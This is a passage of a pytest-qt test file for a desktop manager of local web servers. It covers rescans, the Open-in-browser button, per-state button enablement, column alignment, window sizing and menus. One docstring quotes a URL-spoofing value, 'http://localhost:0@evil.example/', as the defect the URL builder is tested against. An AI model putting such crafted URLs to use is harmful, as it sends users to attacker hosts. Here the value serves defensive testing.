        return FakeScanResult(projects=(FakeDetected(project, "gone"),))

    saves: list = []

    def fake_save(path, merged, *, load) -> None:
        saves.append((path, list(merged), load))

    records = [record("gone", 3001)]
    controller = build_controller(built, list(records), FakeProbe())
    files = registry.ProjectsFile(
        tmp_path / "projects.json",
        save=fake_save,
    )
    context = mainwindow.RescanContext(
        roots=(tmp_path / "roots",),
        scan=blocking_scan,
        now=lambda: "2026-08-14T09:00:00Z",
    )
    window = MainWindow(
        controller,
        Theme.default(),
        [],
        rescan=context,
        projects_file=files,
        load=LoadResult(records=list(records), reasons=[], rows_refused=0),
    )
    qtbot.addWidget(window)

    window._start_rescan()
    assert entered.wait(timeout=5), "the scan never started"
    window.set_project_hidden(Path("/srv/gone"), True)
    release.set()
    qtbot.waitUntil(lambda: not window._rescan_in_flight, timeout=5000)

    assert [r.hidden for r in controller.records()] == [True], (
        "the rescan landed on top of a hide the user had already been told was saved"
    )
    assert [r.hidden for r in saves[-1][1]] == [True], (
        "and the last thing written to disk un-hid it"
    )
    window.shutdown()


def test_hidden_survives_a_rescan(qtbot, built, tmp_path) -> None:
    """`hidden` is a USER field, so a rescan refreshes the detected half around
    it. Asserted rather than assumed — LWSM-1007 INV-1 is what keeps the two
    halves complete, and a field dropped from `USER_FIELDS` would be silent."""
    assert "hidden" in registry.USER_FIELDS


# --- LWSM-1016: open in browser ----------------------------------------------


class RecordingTrust:
    """`SupportsTrust`, recording what the window asked of it."""

    def __init__(self) -> None:
        self.revoked: list[Path] = []
        # Custom commands the window confirmed (LWSM-1029).
        self.commands: list[tuple[Path, str]] = []

    def confirm(self, project: Path, fingerprint: str) -> None:
        raise AssertionError("nothing in these tests confirms")

    def confirm_command(self, project: Path, fingerprint: str) -> str | None:
        self.commands.append((project, fingerprint))
        return None

    def is_command_confirmed(self, project: Path, fingerprint: str) -> bool:
        return (project, fingerprint) in self.commands

    def revoke(self, project: Path) -> None:
        self.revoked.append(project)


class ManagingSupervisor:
    """A supervisor that reports a chosen set of projects as ones IT spawned.

    `running()` is the whole surface `RowView.managed` reads, and since
    LWSM-1141 that is the difference between a server this manager can vouch for
    and one it merely observed on the socket table. A fake that always claimed
    everything could not express the hazard at all.
    """

    def __init__(self, managed=(), pids=None) -> None:
        self._running = {Path(path): object() for path in managed}
        self.trust = RecordingTrust()
        # Each project's own child, where a test needs two groups told apart;
        # OUR_PID otherwise. One PID owned by every project lets a project
        # claim another's port as its own group's (LWSM-1038 § 4.3 step 1).
        self._pids = {Path(path): pid for path, pid in (pids or {}).items()}

    def running(self) -> dict:
        return dict(self._running)

    def owns_pid(self, project: Path, pid: int) -> bool:
        """Ours only if we hold the project AND the pid is in our child's group.

        Both halves, so the fake can express the state LWSM-1167 was wrong
        about: an entry we hold, on a port somebody else is sitting on.
        """
        project = Path(project)
        return project in self._running and pid == self._pids.get(project, OUR_PID)

    def exited(self, project: Path) -> bool:
        return False

    def is_stopping(self, project: Path) -> bool:
        return False


class SlowStoppingSupervisor:
    """A supervisor whose stop never finishes, so a test can stand inside the
    window LWSM-1191 is about.

    `is_stopping` is answered from the future rather than a flag, so the fake's
    reservation lives exactly as long as the real one does.
    """

    def __init__(self, project: Path) -> None:
        from concurrent.futures import Future

        self._project = Path(project)
        self._running = {self._project: object()}
        self.future = Future()

    def running(self) -> dict:
        return dict(self._running)

    def stop_async(self, project: Path):
        self._running.pop(Path(project), None)
        return self.future

    def owns_pid(self, project: Path, pid: int) -> bool:
        return Path(project) == self._project and pid == OUR_PID

    def exited(self, project: Path) -> bool:
        return False

    def is_stopping(self, project: Path) -> bool:
        return Path(project) == self._project and not self.future.done()


def test_start_stays_disabled_while_a_stop_is_still_running(qtbot, built) -> None:
    """The supervisor refuses a Start issued mid-stop (LWSM-1168), so pressing
    one only produces an error — from a control that looked available.

    The route is narrower than LWSM-1191 was filed with, and was measured
    rather than argued. Stop and Restart are both gated on a derived `running`,
    which needs a port, so a project that has never had one cannot be stopped
    from the UI at all. What reaches this state is a project stopped WHILE it
    had a port whose port then goes away under it — which is what a rescan does
    to a project that declares none, and what LWSM-1190 made possible by
    stopping the scanner inventing one.

    LWSM-1133's branch then fires: a port-less project has nothing to wait for,
    so the overlay is dropped on the very next poll while `stop()` may still
    have seconds to run. Keeping the overlay is NOT the fix — that branch
    closed a real defect where a port-less project read `starting` for the
    session with every button dead. Start is gated on the reservation instead,
    which the supervisor knows and nothing needs to infer from the port.
    """
    from lwsm.supervisor import StopOutcome

    supervisor = SlowStoppingSupervisor(Path("/srv/a"))
    controller = ProjectController([record("a", 5005)], FakeProbe(5005), supervisor)
    built.append(controller)
    window = MainWindow(controller, Theme.default(), [])
    qtbot.addWidget(window)
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()

    row = rows_of(window)[0]
    assert row.stop_button.isEnabled(), "precondition: the project reads running"
    row.stop_button.click()
    assert not row.start_button.isEnabled(), (
        "precondition: the stopping overlay disables Start"
    )

    # The rescan that loses the port, with the stop still in flight.
    controller.set_records([record("a", None)])
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()

    assert not rows_of(window)[0].start_button.isEnabled()

    # And it comes BACK. Both halves are asserted here rather than in two
    # tests, because a blanket disable passes the first on its own and this is
    # the defect LWSM-1133 closed: a port-less project whose every button was
    # dead for the life of the session.
    # Inside the wait, not before it: completing the future runs the callback
    # on this thread, so the re-render happens synchronously and a wait armed
    # afterwards would time out on a signal it had already missed.
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        supervisor.future.set_result(StopOutcome())

    assert rows_of(window)[0].start_button.isEnabled()


def opening_window(
    qtbot, built, records, probe, opened: list, managed=None, disclose=None, pids=None
) -> MainWindow:
    """A window whose `openUrl` is a spy — a test must never launch a browser.

    Every record counts as managed unless the caller says otherwise: these tests
    are about the URL and the click, and a window supervising nothing would
    disable Open on every row and make all of them pass for the wrong reason.
    """
    owned = [row.path for row in records] if managed is None else managed
    controller = ProjectController(records, probe, ManagingSupervisor(owned, pids))
    built.append(controller)
    window = MainWindow(
        controller,
        Theme.default(),
        [],
        open_url=lambda url: opened.append(url) or True,
        # Answers yes unless a test says otherwise. A real dialog would block
        # the run with nothing to click it, which is `confirm`'s reason
        # (`CLAUDE.md`), and a default of no would make every foreign-server
        # test pass by refusing rather than by acting.
        disclose=disclose if disclose is not None else (lambda path, holder: True),
    )
    qtbot.addWidget(window)
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()
    return window


def test_open_is_offered_only_while_a_port_is_observed_bound(qtbot, built) -> None:
    """Not while `starting`: there is no bound port yet, so the browser would
    open on nothing and the user would blame the app rather than the wait."""
    opened: list = []
    window = opening_window(qtbot, built, [record("a", 5005)], FakeProbe(5005), opened)
    assert rows_of(window)[0].open_button.isEnabled()

    stopped = opening_window(qtbot, built, [record("b", 6006)], FakeProbe(), opened)
    assert not rows_of(stopped)[0].open_button.isEnabled()


def test_open_uses_the_port_that_is_bound(qtbot, built) -> None:
    """`http://localhost:<bound port>`, built through QUrl rather than
    concatenated — the requested and the bound port differ exactly when a
    project ignored `PORT`."""
    opened: list = []
    window = opening_window(qtbot, built, [record("a", 5005)], FakeProbe(5005), opened)

    rows_of(window)[0].open_button.click()

    assert len(opened) == 1
    assert opened[0].toString() == "http://localhost:5005/"
    assert opened[0].port() == 5005
    assert opened[0].host() == "localhost"


@pytest.mark.integration
def test_open_uses_https_for_a_server_that_speaks_only_https(
    qtbot, built, asks_the_server, tls_server
) -> None:
    """LWSM-1632: the browser opened on an error page."""
    port = tls_server.port
    opened: list = []
    window = opening_window(qtbot, built, [record("a", port)], FakeProbe(port), opened)

    rows_of(window)[0].open_button.click()
    assert opened == [], "the click waited for the server"
    qtbot.waitUntil(lambda: opened != [], timeout=5000)

    assert [url.toString() for url in opened] == [f"https://localhost:{port}/"]


@pytest.mark.integration
def test_open_asks_one_server_once(qtbot, built, asks_the_server, tls_server) -> None:
    """LWSM-1632: the second Open of the same server has nothing to wait for."""
    port, pid = tls_server.port, os.getpid()
    opened: list = []
    window = opening_window(
        qtbot,
        built,
        [record("a", port)],
        FakeProbe(port, holder=pid),
        opened,
        pids={Path("/srv/a"): pid},
    )
    button = rows_of(window)[0].open_button

    button.click()
    qtbot.waitUntil(lambda: len(opened) == 1, timeout=5000)
    button.click()

    assert [url.scheme() for url in opened] == ["https", "https"]
    assert tls_server.plain == 1


@pytest.mark.parametrize("answer", [False, None])
def test_open_uses_http_for_any_other_answer(
    qtbot, built, monkeypatch, asks_the_server, answer
) -> None:
    """LWSM-1632: no clear answer opens the page Open always opened."""
    monkeypatch.setattr(controller_module.health, "speaks_https", lambda port: answer)
    opened: list = []
    window = opening_window(qtbot, built, [record("a", 5005)], FakeProbe(5005), opened)

    rows_of(window)[0].open_button.click()
    qtbot.waitUntil(lambda: opened != [], timeout=5000)

    assert [url.toString() for url in opened] == ["http://localhost:5005/"]


@pytest.mark.parametrize(
    "change", ["holder", "port", "stopped", "stopping", "not ours", None]
)
def test_open_is_refused_when_the_row_changed_while_its_server_was_asked(
    qtbot, built, monkeypatch, asks_the_server, change
) -> None:
    """LWSM-1632 with ADR-0004: the row clicked must be the row opened. `None`
    is the same wait with no change, which does open; the second click made
    during it opens nothing more."""
    gate = threading.Event()
    asked: list[int] = []
    monkeypatch.setattr(
        controller_module.health,
        "speaks_https",
        lambda port: asked.append(port) or gate.wait(5),
    )
    opened: list = []
    ours = Path("/srv/a")
    probe = FakeProbe(5005)
    pids = {ours: OUR_PID}
    window = opening_window(qtbot, built, [record("a", 5005)], probe, opened, pids=pids)
    controller = window._controller
    button = rows_of(window)[0].open_button
    button.click()
    button.click()

    supervisor = controller._supervisor
    if change == "holder":
        probe.holder = supervisor._pids[ours] = OUR_PID + 1
    elif change == "port":
        controller.set_records([record("a", 5006)])
        probe.listening = {5006}
    elif change == "stopped":
        probe.listening.clear()
    elif change == "stopping":
        controller._set_overlay(ours, ProjectStatus.STOPPING)
    elif change == "not ours":
        monkeypatch.setattr(controller_module, "looks_like", lambda pid, path: True)
        supervisor._running.clear()
    with qtbot.waitSignal(controller._signals.done, timeout=5000):
        controller.poll_once()
    gate.set()
    qtbot.waitUntil(lambda: window._opening == {}, timeout=5000)

    assert asked == [5005], "the second click asked the server again"
    if change is None:
        assert [url.toString() for url in opened] == ["https://localhost:5005/"]
    else:
        assert opened == []
        assert "changed before its page could open" in message_of(window)


def test_a_fresh_link_is_opened_as_written_and_its_server_not_asked(
    qtbot, built, monkeypatch, asks_the_server
) -> None:
    """LWSM-1632: the app that wrote the link chose its scheme."""
    asked: list = []
    monkeypatch.setattr(controller_module.health, "speaks_https", asked.append)
    link = openlink.prepare(Path("/srv/a"))
    link.write_text("http://localhost:5005/?token=one\n", encoding="utf-8")
    opened: list = []
    window = opening_window(qtbot, built, [record("a", 5005)], FakeProbe(5005), opened)

    rows_of(window)[0].open_button.click()

    assert [url.toString() for url in opened] == ["http://localhost:5005/?token=one"]
    assert asked == []


def test_open_uses_the_link_a_managed_app_keeps_fresh(qtbot, built) -> None:
    """LWSM-1587: a token-guarded app's one-use link, read at click time."""
    path = openlink.prepare(Path("/srv/a"))
    path.write_text("http://127.0.0.1:5005/?token=one\n", encoding="utf-8")
    opened: list = []
    window = opening_window(qtbot, built, [record("a", 5005)], FakeProbe(5005), opened)

    rows_of(window)[0].open_button.click()
    path.write_text("http://127.0.0.1:5005/?token=two\n", encoding="utf-8")
    rows_of(window)[0].open_button.click()

    assert [url.toString() for url in opened] == [
        "http://127.0.0.1:5005/?token=one",
        "http://127.0.0.1:5005/?token=two",
    ]


def test_open_uses_the_link_of_an_app_run_by_its_own_unit(qtbot, built) -> None:
    """LWSM-1619: a unit this app starts is handed the file in its drop-in, and
    a holder in the project's own unit is the project's server (ADR-0003)."""
    link = openlink.prepare(Path("/srv/a"))
    link.write_text("http://localhost:5005/?t=1\n", encoding="utf-8")
    opened: list = []
    window = opening_window(
        qtbot, built, [record("a", 5005)], FakeProbe(5005), opened, managed=[]
    )

    rows_of(window)[0].open_button.click()

    assert [url.toString() for url in opened] == ["http://localhost:5005/?t=1"]


def test_open_ignores_a_link_file_for_a_server_this_app_did_not_start(
    qtbot, monkeypatch, built
) -> None:
    """Only a server this app started, through its launcher or its own unit,
    was given the file, so only its link is used. "theirs" is a stranger that
    merely looks like the project (LWSM-1619 gave the project's own unit the
    file, which this test's second row was until then)."""
    stranger = OUR_PID + 1
    monkeypatch.setattr(
        controller_module,
        "unit_for_pid",
        lambda pid: None if pid == stranger else "project-own.service",
    )
    for name in ("ours", "theirs"):
        link = openlink.prepare(Path(f"/srv/{name}"))
        link.write_text(f"http://localhost:{5005 if name == 'ours' else 6006}/?t=1")
    opened: list = []
    window = opening_window(
        qtbot,
        built,
        [record("ours", 5005), record("theirs", 6006)],
        FakeProbe(5005, 6006, holders={5005: OUR_PID, 6006: stranger}),
        opened,
        managed=[Path("/srv/ours")],
    )
    ours, theirs = rows_of(window)
    ours.open_button.click()
    theirs.open_button.click()

    assert [url.toString() for url in opened] == [
        "http://localhost:5005/?t=1",
        "http://localhost:6006/",
    ]


def test_open_on_a_wrong_port_row_opens_the_port_our_server_holds(qtbot, built) -> None:
    """LWSM-1519. `running (wrong port)` is ADR-0004's "bound, but not where
    asked": the user set 5005, the server ignored it and bound 5999. Open
    went to 5005, where nothing listens."""
    opened: list = []
    stubborn = dataclasses.replace(record("a", 5999), port_override=5005)
    window = opening_window(qtbot, built, [stubborn], FakeProbe(5999), opened)
    row = rows_of(window)[0]
    assert row._view.status is ProjectStatus.RUNNING_WRONG_PORT, "precondition"

    row.open_button.click()

    assert [url.toString() for url in opened] == ["http://localhost:5999/"]


def test_open_refuses_when_the_held_port_moves_during_the_disclosure(
    qtbot, built
) -> None:
    """A wrong-port row is not `managed` (our group does not hold its
    effective port), so Open discloses first, and polls run under the dialog.
    The port Open would use moved from 5999 to 5998 meanwhile; opening it
    would send the user somewhere they were never shown (LWSM-1445)."""
    opened: list = []
    probe = FakeProbe(5999)
    window_box: list[MainWindow] = []

    def moved_while_open(path, holder) -> bool:
        probe.listening = {5998}
        controller = window_box[0]._controller
        with qtbot.waitSignal(controller.projects_changed, timeout=2000):
            controller.poll_once()
        return True

    stubborn = dataclasses.replace(record("a", 5999), port_override=5005)
    window = opening_window(
        qtbot, built, [stubborn], probe, opened, disclose=moved_while_open
    )
    window_box.append(window)
    row = rows_of(window)[0]
    assert row._view.open_port == 5999, "precondition"

    row.open_button.click()

    assert opened == [], "Open went to a port the user was never shown"
    assert "changed while you were deciding" in message_of(window)


def test_open_on_a_wrong_port_row_with_no_single_port_says_so(qtbot, built) -> None:
    """Two ports held, neither the one asked for or declared: a dev server and
    its websocket port cannot be told apart, so nothing is opened, and the
    user is told why rather than sent to a guess."""
    opened: list = []
    stubborn = dataclasses.replace(record("a", 5000), port_override=5005)
    window = opening_window(qtbot, built, [stubborn], FakeProbe(5998, 5999), opened)
    row = rows_of(window)[0]
    assert row._view.status is ProjectStatus.RUNNING_WRONG_PORT, "precondition"

    row.open_button.click()

    assert opened == []
    assert "not listening on one port" in message_of(window)


def test_open_reads_the_port_at_click_time_not_at_build_time(qtbot, built) -> None:
    """An override or a rescan can move the port. Opening a value cached when
    the button was created is the confidently-wrong failure ADR-0003 records a
    sibling project having shipped — it kept POSTing to the old port while the
    server was perfectly healthy somewhere else."""
    opened: list = []
    # Managed, so Open is offered at all (LWSM-1141) — this test is about which
    # port the button reads, and a disabled button would pass it vacuously.
    controller = ProjectController(
        [record("a", 5005)],
        FakeProbe(5005, 7007),
        ManagingSupervisor([Path("/srv/a")]),
    )
    built.append(controller)
    window = MainWindow(
        controller,
        Theme.default(),
        [],
        open_url=lambda url: opened.append(url) or True,
    )
    qtbot.addWidget(window)
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()

    # A moved port drops what the old port said (review-code 2026-10-08
    # L02-L4): the row reads `unknown`, and Open is withheld, until a poll has
    # looked at 7007. This test used to click straight after `set_records`,
    # which passed only because the row kept `running` from 5005 — the stale
    # evidence that finding removed. So one poll now runs first; its status
    # changes (unknown -> running), so its signal does come.
    controller.set_records([record("a", 7007)])
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()
    rows_of(window)[0].open_button.click()

    assert opened[0].port() == 7007, "the button opened a port that had moved"


def test_a_browser_that_will_not_open_is_reported(qtbot, built) -> None:
    """`openUrl` returns False when the desktop has no handler. Silence here
    looks identical to a browser that opened behind the window."""
    controller = ProjectController(
        [record("a", 5005)], FakeProbe(5005), ManagingSupervisor([Path("/srv/a")])
    )
    built.append(controller)
    window = MainWindow(controller, Theme.default(), [], open_url=lambda _url: False)
    qtbot.addWidget(window)
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()

    rows_of(window)[0].open_button.click()

    assert "Could not open a browser" in message_of(window)


def test_the_url_is_built_not_concatenated() -> None:
    """A port substituted into a string before parsing is how
    `http://localhost:0@evil.example/` gets made. `QUrl` refuses to produce one
    from an integer port, which is the whole reason for the shape."""
    secure = mainwindow.project_url(8080, https=True)
    assert secure.toString() == "https://localhost:8080/"
    url = mainwindow.project_url(8080)
    assert url.scheme() == "http"
    assert url.host() == "localhost"
    assert url.userInfo() == ""
    assert url.toString() == "http://localhost:8080/"


@pytest.mark.parametrize(
    ("status", "expected"),
    [
        # start, stop, restart, open
        (ProjectStatus.STOPPED, (True, False, False, False)),
        (ProjectStatus.RUNNING, (False, True, True, True)),
        (ProjectStatus.UNKNOWN, (True, False, False, False)),
        (ProjectStatus.STARTING, (False, False, False, False)),
        (ProjectStatus.STOPPING, (False, False, False, False)),
    ],
)
def test_which_buttons_each_state_offers(qtbot, status, expected) -> None:
    """Every state against every button, because the interesting ones are the
    two overlay states and no other test reaches them.

    Both overlay states disable all four: a second Stop while one is in flight
    would signal a group whose leader may already be reaped, a Start during a
    stop is the race the pre-flight check exists to refuse, and Open while
    `starting` would launch a browser at a port nothing has bound yet.
    """
    from lwsm.controller import RowView
    from lwsm.mainwindow import ProjectRow

    row = ProjectRow(
        RowView(
            path=Path("/srv/a"),
            name="a",
            effective_port=5005,
            status=status,
            # This test varies the STATE. Ownership is the other axis Open
            # depends on since LWSM-1141 and has its own test below; pinned true
            # here so a failure names the state that broke rather than both.
            managed=True,
        ),
        Theme.default(),
    )
    qtbot.addWidget(row)

    assert (
        row.start_button.isEnabled(),
        row.stop_button.isEnabled(),
        row.restart_button.isEnabled(),
        row.open_button.isEnabled(),
    ) == expected


def test_each_rows_buttons_drive_that_row(qtbot, built) -> None:
    """The bug a one-row fixture cannot see.

    A lambda closing over the loop variable leaves every row's buttons driving
    the LAST project in the list — which looks completely correct until there
    are two rows, and then silently opens, starts and stops the wrong project.
    """
    opened: list = []
    window = opening_window(
        qtbot,
        built,
        [record("a", 5005), record("b", 6006)],
        FakeProbe(5005, 6006),
        opened,
    )

    rows_of(window)[0].open_button.click()

    assert opened[0].port() == 5005, "the first row opened another row's port"


# --- LWSM-1145: the rows line up, because the columns are shared --------------


def aligned_window(qtbot, built, records, probe):
    """A shown window whose rows have deliberately different cell widths.

    A one-row fixture cannot see a per-row bug — `CLAUDE.md` records that trap
    twice over, and column alignment is undefined below two rows anyway.
    """
    window, controller = window_for(qtbot, built, records, probe)
    with qtbot.waitExposed(window):
        window.show()
    return window, controller


UNEVEN = [
    record("a", 80),
    record("a-considerably-longer-project-name", 5005),
    record("mid", 65535),
]


def start_button_xs(window: MainWindow) -> list[int]:
    return [row.start_button.mapTo(window, QPoint(0, 0)).x() for row in rows_of(window)]


def test_every_start_button_lands_at_the_same_x(qtbot, built) -> None:
    """LWSM-1145's acceptance criterion, stated as the user saw it.

    Each `ProjectRow` is its own `QHBoxLayout` and Qt syncs nothing between
    sibling layouts, so before the shared geometry the buttons stepped in and
    out by the width of each project's name.
    """
    window, _ = aligned_window(qtbot, built, UNEVEN, FakeProbe(5005))

    xs = start_button_xs(window)
    assert len(xs) == len(UNEVEN), "the fixture must have more than one row"
    assert len(set(xs)) == 1, f"Start buttons at differing x: {xs}"


def test_the_columns_stay_aligned_after_an_in_place_update(qtbot, built) -> None:
    """Rows are created once and updated in place (LWSM-1131), so the shared
    widths have to be re-derived after an update rather than settled at
    construction — a rescan can rename a project without replacing its row."""
    window, controller = aligned_window(qtbot, built, UNEVEN, FakeProbe(5005))
    row = next(r for p, r in window._rows.items() if p == Path("/srv/mid"))
    # The RENDERED name, not the column width. Width was the precondition until
    # LWSM-1174 capped the name column: the fixture's widest name already sits
    # at the cap, so a rename can no longer widen it and the precondition would
    # fail for a reason that says nothing about alignment. What it was really
    # proving is that the in-place update landed, which the text says directly.
    was = row._name.text()

    renamed = [
        r
        if r.path != Path("/srv/mid")
        else dataclasses.replace(r, name="mid-renamed-to-something-far-longer")
        for r in controller.records()
    ]
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.set_records(renamed)
    qtbot.waitUntil(lambda: row._name.text() != was, timeout=2000)

    assert row is next(r for p, r in window._rows.items() if p == Path("/srv/mid")), (
        "the row must have been updated in place, not rebuilt"
    )
    xs = start_button_xs(window)
    assert len(set(xs)) == 1, f"Start buttons at differing x after update: {xs}"


def test_a_column_shrinks_when_the_widest_project_leaves(qtbot, built) -> None:
    """The guard against a monotonic column.

    `apply_column_widths` sets a fixed width, so a natural width read back off
    `minimumWidth()` could only ever grow — the long name would keep its column
    reserved after the project it belonged to was gone.
    """
    window, controller = aligned_window(qtbot, built, UNEVEN, FakeProbe(5005))
    wide = rows_of(window)[0]._name.width()

    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.set_records([record("a", 80), record("mid", 65535)])
    qtbot.waitUntil(lambda: rows_of(window)[0]._name.width() < wide, timeout=2000)

    assert len(set(start_button_xs(window))) == 1


# --- LWSM-1149: the window opens big enough to read ---------------------------


def many(count: int) -> list:
    return [record(f"project-{i:02d}", 3000 + i) for i in range(count)]


def sized_window(qtbot, built, records):
    window, controller = window_for(qtbot, built, records, FakeProbe())
    with qtbot.waitExposed(window):
        window.show()
    return window, controller


def row_pitch(window: MainWindow) -> int:
    """One row plus the gap under it — the unit the opening height is built in."""
    return rows_of(window)[0].sizeHint().height() + window._rows_layout.spacing()


def test_a_short_list_opens_with_every_row_visible(qtbot, built) -> None:
    """The first impression a new user gets. Qt's own default was ~790x520 with
    the list crushed against the chrome, and there is nothing remembered on a
    first run — restoring a chosen geometry is LWSM-1033's."""
    window, _ = sized_window(qtbot, built, many(5))

    bar = window._scroll.verticalScrollBar()
    assert bar.maximum() == 0, (
        f"5 rows should need no scrolling, but the list overflows by "
        f"{bar.maximum()} px at {window.width()}x{window.height()}"
    )


def test_a_short_list_with_a_message_opens_with_every_row_visible(qtbot, built) -> None:
    """LWSM-1345, LWSM-1579: the opening height counts the notice strip, as it
    counts the menu bar (LWSM-1146). Left out, the window opens one strip
    short and a list that fits scrolls; a message at startup must not change
    that.
    """
    controller = build_controller(built, many(5), FakeProbe())
    window = MainWindow(controller, Theme.default(), ["projects.json: a notice"])
    qtbot.addWidget(window)
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()
    with qtbot.waitExposed(window):
        window.show()

    assert message_of(window), "precondition: the notice is showing"
    bar = window._scroll.verticalScrollBar()
    assert bar.maximum() == 0, (
        f"5 rows and a message should need no scrolling, but the list "
        f"overflows by {bar.maximum()} px at {window.width()}x{window.height()}"
    )


def test_the_opening_height_tracks_the_list_up_to_a_cap(qtbot, built) -> None:
    """Both halves in one test, because either alone is vacuous.

    A window that ignores its content passes 'a long list does not grow the
    window' by never growing at all — which is how the first version of this
    test survived deleting the whole mechanism. Pinning the short case against
    the long one is what makes the pair mean something.
    """
    cap = mainwindow.DEFAULT_VISIBLE_ROWS
    short = sized_window(qtbot, built, many(3))[0]
    full = sized_window(qtbot, built, many(cap))[0]
    over = sized_window(qtbot, built, many(cap + 40))[0]

    assert short.height() < full.height(), (
        f"the opening height must follow the list below the cap: "
        f"3 rows gave {short.height()}, {cap} gave {full.height()}"
    )
    assert full.height() == over.height(), (
        f"the window must stop growing at {cap} rows, not track the list: "
        f"{full.height()} vs {over.height()}"
    )
    assert over._scroll.verticalScrollBar().maximum() > 0, "the rest must scroll"


def test_the_minimum_height_still_shows_three_rows(qtbot, built) -> None:
    """`a sensible minimum below which the columns would collide`.

    The *width* floor is not asserted here and that is deliberate: the columns
    are fixed-width, so Qt's own layout minimum already forbids a window narrow
    enough to clip one, and an assertion about it could not fail. The height is
    the half this code actually decides — a scroll area's minimum is nothing at
    all, so without a floor the window shrinks to a single sliver of list.
    """
    window, _ = sized_window(qtbot, built, many(20))
    pitch = row_pitch(window)

    window.resize(window.minimumSize())
    qtbot.waitUntil(lambda: window.height() == window.minimumHeight(), timeout=2000)

    visible = window._scroll.viewport().height() // pitch
    assert visible >= mainwindow.MIN_VISIBLE_ROWS, (
        f"at its minimum height the window shows {visible} rows, fewer than "
        f"the {mainwindow.MIN_VISIBLE_ROWS} it must stay legible at"
    )


def test_the_opening_size_is_not_reapplied_over_a_user_resize(qtbot, built) -> None:
    """Applied once. It runs from `_sync_rows` because a first run has no
    records and the rows arrive with the first scan — but a second application
    would fight a window the user had already sized by hand."""
    window, controller = sized_window(qtbot, built, many(4))
    window.resize(window.width() + 200, window.height() + 150)
    qtbot.waitUntil(lambda: window.height() > window.minimumHeight(), timeout=2000)
    chosen = window.size()

    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.set_records(many(6))
    qtbot.wait(50)

    assert window.size() == chosen, (
        f"the window was resized out from under the user: {window.size()} was {chosen}"
    )


def test_the_geometry_waits_for_the_rows_a_first_run_has_not_scanned_yet(
    qtbot, built, tmp_path
) -> None:
    """A first run opens with an empty registry, so there is no row to measure
    until the scan lands."""
    window, _ = rescan_window(
        qtbot,
        built,
        [],
        tmp_path,
        FakeScanResult(
            projects=(
                FakeDetected(
                    path=tmp_path / "found", name="found", port=FakePortFinding(5005)
                ),
            )
        ),
    )
    with qtbot.waitExposed(window):
        window.show()
    assert not window._geometry_applied, "nothing to measure with no rows"

    run_rescan(qtbot, window)

    assert window._geometry_applied, "the first rows must set the opening size"
    assert window.minimumHeight() > 0


def test_rescan_is_a_control_not_a_full_width_strip(qtbot, built, tmp_path) -> None:
    """A button stretched across the window reads as its primary purpose, and
    rescanning is not what the user came here to do."""
    window, _ = rescan_window(qtbot, built, many(3), tmp_path, FakeScanResult())
    with qtbot.waitExposed(window):
        window.show()

    button = window._rescan_button
    assert button.width() < window.width() // 2, (
        f"Rescan is {button.width()} px wide in a {window.width()} px window"
    )
    left = button.mapTo(window, QPoint(0, 0)).x()
    assert left > window.width() // 2, "Rescan should sit at the right of its strip"


# --- LWSM-1146: the menu bar -------------------------------------------------


def menu_titles(window: MainWindow) -> list[str]:
    """Top-level menu labels, in bar order."""
    return [action.text() for action in window.menuBar().actions()]


def entry_texts(menu) -> list[str]:
    return [action.text() for action in menu.actions() if not action.isSeparator()]


def two_rows() -> list[ProjectRecord]:
    """Two, never one. A one-row fixture has hidden a per-row bug in this file
    twice, and a bar that is a window-level singleton is exactly the shape that
    reads as fine against a single row."""
    return [record("a", 5005), record("b", None)]


def test_the_bar_offers_settings_and_carries_its_own_mnemonics(qtbot, built) -> None:
    """LWSM-1146 owns the BAR, not the dialog.

    The `&` is asserted because it is the whole of the item's "must not
    foreclose LWSM-1040" clause: a bar built without mnemonics is unreachable
    from the keyboard until someone adds them, which is `§ O8` clause 2
    retrofitted, and § O8 exists to stop exactly that.
    """
    window, _ = window_for(qtbot, built, two_rows(), FakeProbe(5005))

    # LWSM-1033's View menu sits between them. A third top-level menu for one
    # action was the decision this whole-list assertion demands: "Centre on
    # screen" is a verb, and every entry in Settings is a choice that then
    # stays chosen.
    assert menu_titles(window) == ["&File", "&View", "&Settings"]
    # LWSM-1031 added the Theme submenu ABOVE Preferences, because it is the
    # entry that works today; LWSM-1032's Text size joined it for the same
    # reason. Asserted as the whole list rather than as membership, so an entry
    # added without a decision about its placement lands here as a failure.
    assert entry_texts(window._settings_menu) == [
        "&Theme",
        "Te&xt size",
        "&Preferences...",
    ]
    assert all("&" in title for title in menu_titles(window))
    assert "&" in window._theme_menu.title()


def test_preferences_opens_the_injected_dialog(qtbot, built) -> None:
    """The seam LWSM-1018 attaches through, and the reason this item could land
    without it — the same injection shape as `confirm` and `open_url`."""
    opened: list[str] = []
    controller = build_controller(built, two_rows(), FakeProbe(5005))
    window = MainWindow(
        controller,
        Theme.default(),
        [],
        open_settings=lambda: opened.append("dialog"),
    )
    qtbot.addWidget(window)

    window._settings_action.trigger()

    assert opened == ["dialog"]


def test_preferences_with_no_dialog_says_so_rather_than_doing_nothing(
    qtbot, built
) -> None:
    """A menu entry that does nothing when chosen is indistinguishable from a
    broken one, which is why the default is a message and not a silent pass or
    a greyed entry."""
    window, _ = window_for(qtbot, built, two_rows(), FakeProbe(5005))

    window._settings_action.trigger()

    assert message_of(window) == "Settings are not available yet."


def test_a_window_with_nothing_to_rescan_has_no_rescan_entry(qtbot, built) -> None:
    """The same rule the button follows: no context, no control. Asserted on
    the File menu's contents as well as on the attribute, because an entry that
    exists but is never reached would satisfy the attribute alone."""
    window, _ = window_for(qtbot, built, two_rows(), FakeProbe())

    assert window._rescan_action is None
    assert entry_texts(window._file_menu) == ["&Quit"]
    window.shutdown()


def test_rescan_from_the_menu_greys_the_button_with_it(qtbot, built, tmp_path) -> None:
    """One control with two faces.

    Written with the enable/disable in two places, the menu entry stayed live
    while the button greyed — an offer to start a second merge over the first,
    invisible to every test that only ever clicked the button. The assertions
    run before the loop is spun, so the worker's completion signal has not been
    delivered yet.
    """
